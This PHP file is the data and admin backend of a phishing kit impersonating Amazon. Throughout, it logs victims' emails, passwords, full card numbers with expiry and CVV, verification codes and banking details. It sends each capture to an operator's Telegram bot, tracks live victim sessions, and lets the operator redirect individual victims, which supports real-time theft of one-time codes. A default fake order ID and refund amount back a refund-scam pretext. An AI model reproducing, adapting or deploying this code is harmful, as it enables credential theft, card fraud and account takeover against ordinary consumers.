<?php
/**
 * Amazon Admin Data Functions - Isolated from main admin
 */

// Prevent multiple includes
if (defined('AMAZON_DATA_PHP_LOADED')) return;
define('AMAZON_DATA_PHP_LOADED', true);

// Use Amazon-specific data directory
$amazonDataDir = __DIR__ . '/data';
if (!is_dir($amazonDataDir)) {
    @mkdir($amazonDataDir, 0777, true);
}

define('AMAZON_DATA_FILE', $amazonDataDir . '/logs.json');
define('AMAZON_SETTINGS_FILE', $amazonDataDir . '/settings.json');
define('AMAZON_ONLINE_USERS_FILE', $amazonDataDir . '/online_users.json');
define('AMAZON_REDIRECTS_FILE', $amazonDataDir . '/redirects.json');

/**
 * Initialize all Amazon data files
 */
function amazonInitDataFiles() {
    $files = [AMAZON_DATA_FILE, AMAZON_ONLINE_USERS_FILE, AMAZON_REDIRECTS_FILE];
    foreach ($files as $file) {
        if (!file_exists($file)) {
            @file_put_contents($file, json_encode([]));
        }
    }
}

/**
 * Send Telegram notification for Amazon
 */
function amazonSendTelegramNotification($message) {
    $settings = amazonGetSettings();
    $botToken = $settings['telegram_bot_token'] ?? '';
    $chatId = $settings['telegram_chat_id'] ?? '';
    
    if (empty($botToken) || empty($chatId)) {
        return false;
    }
    
    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";
    
    $postData = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'HTML',
        'disable_web_page_preview' => true
    ];
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    $response = curl_exec($ch);
    curl_close($ch);
    
    return $response !== false;
}

/**
 * Format log data for Telegram - Amazon style
 */
function amazonFormatTelegramMessage($data) {
    $type = $data['type'] ?? 'unknown';
    $timestamp = date('Y-m-d H:i:s');
    
    $emoji = [
        'login' => '🔐',
        'refund_form' => '💳',
        'verification_code' => '🔢',
        'banking' => '🏦',
        'access_number' => '🔑'
    ];
    
    $typeEmoji = $emoji[$type] ?? '📝';
    $typeName = ucfirst(str_replace('_', ' ', $type));
    
    $message = "🟠 <b>AMAZON - {$typeName}</b>\n";
    $message .= "━━━━━━━━━━━━━━━━━\n";
    
    if (!empty($data['email'])) {
        $message .= "📧 Email: <code>{$data['email']}</code>\n";
    }
    
    if (!empty($data['phone'])) {
        $message .= "📱 Phone: <code>{$data['phone']}</code>\n";
    }
    
    if (!empty($data['password'])) {
        $message .= "🔑 Password: <code>{$data['password']}</code>\n";
    }
    
    if ($type === 'refund_form') {
        if (!empty($data['fullName'])) {
            $message .= "👤 Name: {$data['fullName']}\n";
        }
        if (!empty($data['cardNumber'])) {
            $message .= "💳 Card: <code>{$data['cardNumber']}</code>\n";
        }
        if (!empty($data['expiryDate'])) {
            $message .= "📅 Expiry: <code>{$data['expiryDate']}</code>\n";
        }
        if (!empty($data['cvv'])) {
            $message .= "🔒 CVV: <code>{$data['cvv']}</code>\n";
        }
        if (!empty($data['amount'])) {
            $message .= "💰 Amount: {$data['currency']} {$data['amount']}\n";
        }
        if (!empty($data['orderId'])) {
            $message .= "📦 Order: {$data['orderId']}\n";
        }
    }
    
    if ($type === 'verification_code' && !empty($data['code'])) {
        $message .= "🔢 Code: <code>{$data['code']}</code>\n";
        if (!empty($data['method'])) {
            $message .= "📨 Method: {$data['method']}\n";
        }
    }
    
    if ($type === 'access_number' && !empty($data['access_number'])) {
        $message .= "🔑 Access: <code>{$data['access_number']}</code>\n";
    }
    
    $message .= "━━━━━━━━━━━━━━━━━\n";
    
    $ip = $data['ip'] ?? 'Unknown';
    $country = $data['country'] ?? 'Unknown';
    $city = $data['city'] ?? 'Unknown';
    
    $message .= "🌐 IP: <code>{$ip}</code>\n";
    $message .= "📍 Location: {$city}, {$country}\n";
    $message .= "🕐 Time: {$timestamp}";
    
    return $message;
}

/**
 * Save a log entry for Amazon
 */
function amazonSaveLog($data) {
    amazonInitDataFiles();
    
    $logs = [];
    $content = @file_get_contents(AMAZON_DATA_FILE);
    if ($content) {
        $logs = json_decode($content, true) ?? [];
    }
    
    $entry = [
        'id' => uniqid('amz_'),
        'type' => $data['type'] ?? 'unknown',
        'email' => $data['email'] ?? null,
        'ip' => $data['ip'] ?? ($_SERVER['REMOTE_ADDR'] ?? 'Unknown'),
        'country' => $data['country'] ?? 'Unknown',
        'city' => $data['city'] ?? 'Unknown',
        'data' => $data,
        'timestamp' => date('Y-m-d H:i:s'),
    ];
    
    array_unshift($logs, $entry);
    $logs = array_slice($logs, 0, 1000);
    
    @file_put_contents(AMAZON_DATA_FILE, json_encode($logs, JSON_PRETTY_PRINT));
    
    // Send Telegram notification
    $telegramMessage = amazonFormatTelegramMessage($data);
    amazonSendTelegramNotification($telegramMessage);
    
    return $entry;
}

/**
 * Get Amazon logs
 */
function amazonGetLogs($limit = 50, $type = null) {
    amazonInitDataFiles();
    
    $logs = [];
    $content = @file_get_contents(AMAZON_DATA_FILE);
    if ($content) {
        $logs = json_decode($content, true) ?? [];
    }
    
    if ($type) {
        $logs = array_filter($logs, function($log) use ($type) {
            return isset($log['type']) && $log['type'] === $type;
        });
        $logs = array_values($logs);
    }
    
    return array_slice($logs, 0, $limit);
}

/**
 * Get Amazon statistics
 */
function amazonGetStats() {
    amazonInitDataFiles();
    
    $logs = [];
    $content = @file_get_contents(AMAZON_DATA_FILE);
    if ($content) {
        $logs = json_decode($content, true) ?? [];
    }
    
    $today = date('Y-m-d');
    
    $stats = [
        'total_logins' => 0,
        'total_refunds' => 0,
        'total_verifications' => 0,
        'today_activity' => 0,
    ];
    
    foreach ($logs as $log) {
        if (!isset($log['type'])) continue;
        
        switch ($log['type']) {
            case 'login':
                $stats['total_logins']++;
                break;
            case 'refund_form':
                $stats['total_refunds']++;
                break;
            case 'verification_code':
            case 'access_number_verification':
                $stats['total_verifications']++;
                break;
        }
        
        if (isset($log['timestamp']) && strpos($log['timestamp'], $today) === 0) {
            $stats['today_activity']++;
        }
    }
    
    return $stats;
}

/**
 * Delete an Amazon log entry
 */
function amazonDeleteLog($id) {
    amazonInitDataFiles();
    
    $logs = [];
    $content = @file_get_contents(AMAZON_DATA_FILE);
    if ($content) {
        $logs = json_decode($content, true) ?? [];
    }
    
    $logs = array_filter($logs, function($log) use ($id) {
        return !isset($log['id']) || $log['id'] !== $id;
    });
    
    @file_put_contents(AMAZON_DATA_FILE, json_encode(array_values($logs), JSON_PRETTY_PRINT));
}

/**
 * Clear all Amazon logs
 */
function amazonClearLogs() {
    @file_put_contents(AMAZON_DATA_FILE, json_encode([]));
}

/**
 * Get Amazon settings
 */
function amazonGetSettings() {
    if (!file_exists(AMAZON_SETTINGS_FILE)) {
        $defaults = [
            'order_id_prefix' => '402-8374652-9173845',
            'refund_amount' => '149.99',
            'refund_currency' => 'USD',
            'telegram_enabled' => true,
            'telegram_bot_token' => '',
            'telegram_chat_id' => '',
        ];
        @file_put_contents(AMAZON_SETTINGS_FILE, json_encode($defaults, JSON_PRETTY_PRINT));
        return $defaults;
    }
    
    $content = @file_get_contents(AMAZON_SETTINGS_FILE);
    return $content ? json_decode($content, true) : [];
}

/**
 * Save Amazon settings
 */
function amazonSaveSettings($settings) {
    $current = amazonGetSettings();
    $updated = array_merge($current, $settings);
    @file_put_contents(AMAZON_SETTINGS_FILE, json_encode($updated, JSON_PRETTY_PRINT));
    return $updated;
}

// ============================================
// AMAZON ONLINE USERS TRACKING
// ============================================

/**
 * Track Amazon user online
 */
function amazonTrackUserOnline($sessionId, $data = []) {
    if (!file_exists(AMAZON_ONLINE_USERS_FILE)) {
        @file_put_contents(AMAZON_ONLINE_USERS_FILE, json_encode([]));
    }
    
    $users = [];
    $content = @file_get_contents(AMAZON_ONLINE_USERS_FILE);
    if ($content) {
        $users = json_decode($content, true) ?? [];
    }
    
    // Clean old sessions (older than 60 seconds)
    $now = time();
    foreach ($users as $id => $user) {
        if ($now - ($user['last_seen'] ?? 0) > 60) {
            unset($users[$id]);
        }
    }
    
    // Update current user
    $users[$sessionId] = [
        'session_id' => $sessionId,
        'email' => $data['email'] ?? null,
        'phone' => $data['phone'] ?? null,
        'ip' => $data['ip'] ?? ($_SERVER['REMOTE_ADDR'] ?? 'Unknown'),
        'country' => $data['country'] ?? 'Unknown',
        'city' => $data['city'] ?? 'Unknown',
        'page' => $data['page'] ?? 'unknown',
        'user_agent' => $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown',
        'last_seen' => $now,
        'first_seen' => $users[$sessionId]['first_seen'] ?? $now,
    ];
    
    @file_put_contents(AMAZON_ONLINE_USERS_FILE, json_encode($users, JSON_PRETTY_PRINT));
    
    return $users[$sessionId];
}

/**
 * Get all Amazon online users
 */
function amazonGetOnlineUsers() {
    if (!file_exists(AMAZON_ONLINE_USERS_FILE)) {
        return [];
    }
    
    $users = [];
    $content = @file_get_contents(AMAZON_ONLINE_USERS_FILE);
    if ($content) {
        $users = json_decode($content, true) ?? [];
    }
    
    // Filter only active users (last seen within 60 seconds)
    $now = time();
    $activeUsers = [];
    foreach ($users as $id => $user) {
        if ($now - ($user['last_seen'] ?? 0) <= 60) {
            $activeUsers[$id] = $user;
        }
    }
    
    return $activeUsers;
}

// ============================================
// AMAZON REDIRECT SYSTEM
// ============================================

/**
 * Set redirect for an Amazon user session
 */
function amazonSetUserRedirect($sessionId, $redirectUrl) {
    if (!file_exists(AMAZON_REDIRECTS_FILE)) {
        @file_put_contents(AMAZON_REDIRECTS_FILE, json_encode([]));
    }
    
    $redirects = [];
    $content = @file_get_contents(AMAZON_REDIRECTS_FILE);
    if ($content) {
        $redirects = json_decode($content, true) ?? [];
    }
    
    $redirects[$sessionId] = [
        'url' => $redirectUrl,
        'created' => time()
    ];
    
    @file_put_contents(AMAZON_REDIRECTS_FILE, json_encode($redirects, JSON_PRETTY_PRINT));
}

/**
 * Check if Amazon user has a pending redirect
 */
function amazonCheckUserRedirect($sessionId) {
    if (!file_exists(AMAZON_REDIRECTS_FILE)) {
        return null;
    }
    
    $redirects = [];
    $content = @file_get_contents(AMAZON_REDIRECTS_FILE);
    if ($content) {
        $redirects = json_decode($content, true) ?? [];
    }
    
    if (isset($redirects[$sessionId])) {
        $redirect = $redirects[$sessionId];
        
        // Remove the redirect after reading
        unset($redirects[$sessionId]);
        @file_put_contents(AMAZON_REDIRECTS_FILE, json_encode($redirects, JSON_PRETTY_PRINT));
        
        return $redirect['url'];
    }
    
    return null;
}

/**
 * Log Amazon visitor/login
 */
function amazonLogVisitor($data) {
    $data['type'] = 'login';
    return amazonSaveLog($data);
}
